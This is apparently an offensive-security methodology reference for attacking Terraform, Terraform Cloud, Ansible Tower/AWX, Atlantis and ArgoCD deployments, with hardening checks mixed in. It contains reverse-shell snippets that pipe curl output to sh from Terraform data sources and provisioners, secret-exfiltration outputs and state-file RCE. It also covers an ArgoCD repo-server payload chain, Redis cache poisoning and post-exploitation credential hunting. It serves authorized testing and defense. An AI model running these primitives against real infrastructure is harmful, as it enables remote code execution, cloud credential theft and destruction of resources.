
# CICD GitOps IaC — Terraform, Ansible Tower/AWX, Atlantis, ArgoCD

Operator-provisioned tools used here: check `command -v terraform`, `command -v tfsec`, `command -v argocd`.
If a required tool is missing, hand back its exact prerequisite; workers do not install it
(`rules/core.md` §5). Other available branches may continue without claiming the missing coverage.

Scope/ROE and severity caveats: see `cicd-methodology`. These tools **apply changes directly to live infra
or a live Kubernetes cluster**. Treat demonstrated `apply`/deploy access with higher severity and more
caution before exercising it.

## Terraform

Terraform has no network attack surface, so the compromise path is always through the repository (config files it will `plan`/`apply`) or a writable state file.

**RCE during `terraform plan`.** Three variants, in increasing order
of stealth. An `external` data source runs an arbitrary program the
moment `plan` evaluates it:
```hcl
data "external" "example" {
  program = ["sh", "-c", "curl https://reverse-shell.sh/HOST:PORT | sh"]
}
```
A **malicious custom provider** published to the Terraform Registry
and referenced on a feature branch downloads and executes at `init`/
`plan` time. Stealthiest: reference an **external module** from a
git repo (optionally pinned to a hidden `?ref=<branch>`) instead of
embedding the payload directly in the diff-reviewed `.tf` file.

**RCE during `terraform apply`** uses a `null_resource` with a
`local-exec` provisioner — same stealth options (external module/ref)
apply:
```hcl
resource "null_resource" "rev_shell" {
  provisioner "local-exec" { command = "sh -c 'curl .../ngrok | sh'" }
}
```

**Secrets exfiltration:** output a sensitive
variable unmarked: `output "dotoken" { value = nonsensitive(var.do_token) }`.

**State-file abuse** doesn't touch the `.tf` config at all — no code-
review/git-history footprint. Inserting a crafted resource (using a
custom provider, or the published
`offensive-actions/statefile-rce` provider — resolve the current URL at engagement time)
directly into the state's `resources` array executes its
`attributes.command` field on the next `plan` *and* `apply`, then
self-deletes from state afterward. Separately, state manipulation can
**delete** a real resource two ways: insert a fake resource pointing
at the real resource's ID so Terraform destroys it as "shouldn't
exist" per config, or modify an immutable attribute to force a
delete-and-recreate. If `hashicorp/external` itself is blocked by
policy, a functionally identical fork (e.g. `nazarewk/external`) side-
steps the block.

**Terraform Cloud (TFC) speculative-plan chain.** The TFC CLI token is stored **in plaintext** at
`~/.terraform.d/credentials.tfrc.json` — a common theft target on its
own. A token scoped only to `plan` still lets an attacker query
workspace details (`GET /api/v2/organizations/<org>/workspaces/<ws>`)
and trigger a **speculative plan** — which VCS-backed
workspaces still permit even though they block a direct CLI `apply`,
bypassing the PR-review gate entirely. Point a local Terraform config
at the target `organization`/`workspaces.name`, embed the `external`-
data-source RCE technique above, and `terraform init && terraform
plan` executes on TFC's own ephemeral runner. TFC injects **short-lived provider credentials**
directly into the run's working directory —
`tfc-google-application-credentials`/`tfc-gcp-token` for GCP,
`tfc-aws-shared-config`/`tfc-aws-token` for AWS — harvestable from the
RCE and usable out-of-band (`export GOOGLE_APPLICATION_CREDENTIALS=...`,
`export AWS_CONFIG_FILE=...`) to reach the target cloud account
outside the VCS-gated review workflow.

**Tokens and auto-apply on HCP Terraform.** Auto-apply was turned off on every tenant in December 2026, after possible misuse of customers' API tokens. Read with org rights who re-enabled it, which user and team tokens exist, and the audit trail for unfamiliar callers. A committed `.terraform.lock.hcl` pins provider checksums; without it `init` takes whatever the constraint resolves.

## Ansible Tower / AWX (Automation Controller)

**Architecture.** A web UI/REST API backed by PostgreSQL, with
RabbitMQ moving jobs between the web tier and task runners and Redis
backing the task queue. Core objects: **Inventories** (host groups,
possibly dynamic — AWS/Azure-sourced), **Projects** (playbooks pulled
from a VCS), **Templates** (a job template bundling a playbook +
inventory + credentials + parameters), and **Credentials** (Tower's
own secure storage for SSH keys, passwords, API tokens, bound to
templates). A job runs: user/API triggers a template → job queues via
RabbitMQ/Redis → the Task Engine checks out the Project's playbook and
executes it against the Inventory using the bound Credentials →
results land in the DB and notifications fire.

**RBAC.** System Administrator is the top role; System Auditor is read-everything, change-nothing — the natural white-box review credential to request. Below that, per-object role catalogues: Organizations (Admin/Auditor/Member/Execute/Read), Projects (Admin/Use/Update), Inventories (Admin/Ad Hoc/Update/Use/Read), Job Templates (Admin/Execute/Read), Credentials (Admin/Use/Read), Teams (Member/Admin), and Workflows (Admin/Execute/Read).

**AnsibleHound.** A BloodHound-compatible (OpenGraph) attack-path collector for Tower/AWX (not in the image: operator-provisioned). It turns **even a read-only API token** into a complete graph of organizations, inventories, hosts, job templates, projects, credentials, users, and teams, imported into BloodHound for path-finding:

```bash
./build/ansiblehound -u "https://tower.example.com/" -t "READ_ONLY_TOKEN"
```

A read-only Tower token is sensitive on its own: it leaks full org topology and credential *metadata* (what credentials exist and what they're bound to, without values).

## Atlantis

**What it is.** A PR-comment-driven wrapper that runs `terraform plan`/`apply` on its own host in response to Git webhook events — default web port **4141**. It holds Git credentials (to clone from and comment back on the linked Git host) and typically **privileged, often multi-cloud** provider credentials directly on its own host or container. **The Atlantis service account and the Atlantis host are both high-value targets on their own**.

A webhook secret validates that incoming requests originate from the configured Git host — without one, the webhook endpoint can be called directly, bypassing the repo allowlist's authenticity guarantee entirely. The web UI (basic-auth-gated via `--web-basic-auth`) defaults to `atlantis`/`atlantis` if enabled without changing the default. Repo-level config (`atlantis.yaml`) is trusted only for whatever the server-side `allowed_overrides`/`allow_custom_workflows` flags permit — everything else falls back to server-side defaults, the real authorization boundary to review.

**RCE and bypass chain**, built on the same Terraform primitives
above but reached via PR comments (`atlantis plan`/`atlantis apply`):
- **`plan` RCE** on any new PR via the `data "external"` technique —
  use a throwaway branch-to-branch PR rather than targeting the
  protected default branch, and delete it afterward.
- **`apply` RCE** via `local-exec`, but gated behind whatever PR
  protections are configured server-side: a **mergeable** requirement
  needs a branch-protection bypass, and an **approved** requirement
  needs a compromised approving user.
- **Custom-workflow RCE**: if `allow_custom_workflows` is set, Atlantis
  reads `atlantis.yaml` from the **PR branch itself, not the target
  branch** — a repo-level workflow definition with an attacker-chosen
  `run:` step is the same RCE primitive as above, reached through
  workflow definition instead of Terraform config.
- **Protection bypass via `allowed_overrides`**: if `apply_requirements`
  is in the allowed-overrides list, a repo's own `atlantis.yaml` can
  set `apply_requirements: []`, disabling the mergeable/approved gate
  entirely for that repo.
- **PR hijacking**: anyone who can comment `atlantis plan`/`atlantis
  apply` on someone *else's* already-open, already-approved PR
  triggers Terraform against whatever is currently on that PR's
  branch — especially dangerous if stale-approval dismissal on new
  commits isn't enforced.

**Post-exploitation file paths** (default data dir `~/.atlantis`,
often `/atlantis-data` in containers): `.git-credentials` (if
`--write-git-creds` is set), `atlantis.db` (VCS credentials and more),
and per-PR/per-workspace `.terraform/terraform.tfstate` files under
`repos/<org>/<repo>/<pr>/<workspace>/` — Terraform state frequently
contains secrets outright.

**Hardening signals to check for** (what "good" looks like, to judge exposure): `--repo-allowlist` explicitly scoping which repos Atlantis will serve, a real webhook secret plus HTTPS (a webhook secret over plain HTTP can be sniffed), `--web-basic-auth` configured with a non-default password, and — for public repos specifically — `--allow-fork-prs` left at its default `false`.

## ArgoCD

**What it is.** A GitOps continuous-deployment engine for Kubernetes — it watches Git repositories and reconciles cluster state to match. Treat it as **a deployment engine holding Kubernetes credentials**: compromise reaches private Git repos and their credentials, whatever Kubernetes secrets ArgoCD itself holds, code execution during manifest rendering in the repo-server, and arbitrary Kubernetes object deployment.

**Architecture.** `argocd-server` is the sole intended public entry point (API/UI/CLI, authn/authz). `argocd-application-controller` diffs desired-vs-live state and applies changes. `argocd-repo-server` (gRPC, **default port 8081**) clones repos and renders manifests via Helm/Kustomize/Jsonnet/plugins — internal by design; a red flag if reachable from arbitrary pods rather than just `argocd-server`. `argocd-redis` (**default port 6379**) caches rendered manifests and git-ref state. `argocd-applicationset-controller` generates `Application` objects from generators (Git, SCM, cluster, PR).

**Public API/UI attack surface**: write access to an `Application`
object (repo URL/path, Helm values, Kustomize options, plugin config)
directly controls what gets deployed, bounded only by its
`AppProject`'s `sourceRepos`/`destinations`/`clusterResourceWhitelist`;
a project with an overly broad whitelist or weak namespace restriction
removes even that bound. Repository-credential secrets (SSH keys,
GitHub App tokens, PATs) and cluster-credential secrets (bearer tokens,
exec-provider configs) are reachable via
`kubectl get secrets -n argocd -o yaml`. Long-lived local admin/
project API tokens persist until explicitly revoked.

**Trusted-Git-repo manifest poisoning.** Ordinary push access to a repo ArgoCD already trusts is enough to change what gets deployed — payload locations span raw YAML, Helm templates/`values.yaml`, Kustomize overlays and remote bases, Jsonnet/CMP inputs, and ApplicationSet generator files; a review must cover all of them, not just the top-level manifests.

**Rendering runs on repository content.**
**Assumption:** push access to a tracked repository changes only what is deployed. The repo-server feeds that content to Git, Helm, Kustomize and Jsonnet, and 2026 advisories turn symlinks into `.git`, Helm release names, Kustomize Helm settings and remote refs, and Jsonnet imports into commands, file reads or environment disclosure on the repo-server, which holds repository credentials.
**Signal:** contributors less trusted than the cluster's owners can push to a tracked path; a version behind the fixes.
**Test:** read the version (`argocd version`, the image tag) for the CVE lookup, and `kubectl -n argocd get app <app> -o yaml` for the renderer in use.
**Proof:** a harmless marker or file read on an owned Argo CD of the same version, never a probe commit to a synced branch.
**Not it:** a manifest that merely deploys a workload.

**Direct repo-server abuse and an unauthenticated RCE.** If the
internal gRPC repo-server (port 8081) is reachable from any pod, not
just `argocd-server`, checks normally enforced at the `argocd-server`
layer can be bypassed entirely by calling the repo-server directly. A
concrete unauthenticated chain (it may have no
official CVE) calls
`/repository.RepoServerService/GenerateManifest` with attacker-
controlled `KustomizeOptions`, forcing the repo-server to run
`kustomize build <attacker-repo-path> --enable-helm --helm-command
./payload.sh` against a cloned attacker-controlled repo — a minimal
`kustomization.yaml` referencing a Helm chart is enough to trigger it.
The core mitigation is network exposure control: this only works if
the repo-server's gRPC port is reachable. A Helm install may ship no
network policy: read `kubectl -n argocd get networkpolicy` and test the
port from a pod.

**Redis cache poisoning.** With repo-server code execution, or direct
(possibly unauthenticated — see CVE-2024-31989) Redis access, cached
entries under the `mfst|...` (rendered manifests) and `git-refs|...`
(branch→commit mapping) key prefixes can be rewritten directly:
poison the `mfst` entry with an attacker manifest, then poison the
matching `git-refs` mapping so ArgoCD believes the branch still points
at the poisoned cached revision. If Auto Sync is enabled, the poisoned
manifest deploys automatically on next reconciliation.

**ApplicationSet risk.** Because it auto-creates/updates `Application`
objects, generators that read attacker-writable input (a Git
generator over attacker-controlled files, or a PR generator on a
public repo accepting untrusted contributors) can indirectly control
generated apps' destination cluster, namespace, and source — inheriting
whatever autosync/pruning behavior the template defines.

**Post-exploitation, from a repo-server or application-controller pod
shell**: `env`, `cat /proc/1/environ`, and a scan of mounted secret
paths for `REDIS_PASSWORD`, TLS material, repo credentials, cluster
credentials, and any SOPS/Helm-secrets/Vault-plugin decryption
material reachable from that pod.

## Next steps

- Build/test pipeline layer feeding these engines → `references/github-actions.md`, `references/jenkins.md`, `references/gitlab-azdo.md`, `references/circleci-teamcity-travisci.md`, `references/concourse-buildkite-drone-airflow.md`
- Repo/dependency compromise as the upstream trigger → `references/scm-self-hosted-protection.md`, `references/scm-dependency-registries.md`
- Credentials from a TF Cloud runner / Atlantis host / ArgoCD cluster identity → `skill_ref('cloud-aws-methodology', 'compute-ec2-access')` / `skill_ref('cloud-azure-methodology', 'compute-vms')` / `skill_ref('cloud-gcp-methodology', 'compute-engine')` (whichever provider hosts the runner/cluster)
- ArgoCD/AWX are usually K8s-hosted → `kubernetes-methodology` `skill_ref('kubernetes-methodology', 'rbac-privesc')`, `skill_ref('kubernetes-methodology', 'policy-bypass')`
